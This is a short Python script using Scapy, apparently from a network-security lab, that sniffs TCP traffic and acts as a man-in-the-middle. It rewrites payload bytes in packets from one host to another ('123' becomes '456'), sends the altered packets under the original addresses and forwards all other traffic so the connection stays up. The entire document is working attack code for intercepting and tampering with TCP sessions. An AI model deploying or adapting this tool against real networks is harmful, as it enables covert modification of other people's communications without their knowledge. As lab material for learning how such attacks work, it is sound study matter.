#!/usr/bin/python3
from scapy.layers.inet import IP, TCP
from scapy.sendrecv import send, sendp, sniff

IP_A = "192.168.60.2"
IP_B = "192.168.60.1"
iface = "eth0"


def spoof_pkt(pkt):
    if IP in pkt and TCP in pkt:
        # 处理 A -> B 方向的包，替换 "123" 为 "456"
        if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
            old_data = bytes(pkt[TCP].payload)
            if old_data:
                new_data = old_data.replace(b"123", b"456")
                if new_data != old_data:
                    print(f"[*] A->B Modified: {old_data} -> {new_data}")
                    ip = IP(src=pkt[IP].src, dst=pkt[IP].dst)
                    tcp = TCP(sport=pkt[TCP].sport, dport=pkt[TCP].dport,
                              seq=pkt[TCP].seq, ack=pkt[TCP].ack,
                              flags=pkt[TCP].flags)
                    newpkt = ip / tcp / new_data
                    send(newpkt, verbose=False)
                    return
        # 其他包都转发，保持连接
        sendp(pkt, iface=iface, verbose=False)


print("[*] Starting MITM sniffing and spoofing...")
sniff(iface=iface, filter="tcp", prn=spoof_pkt)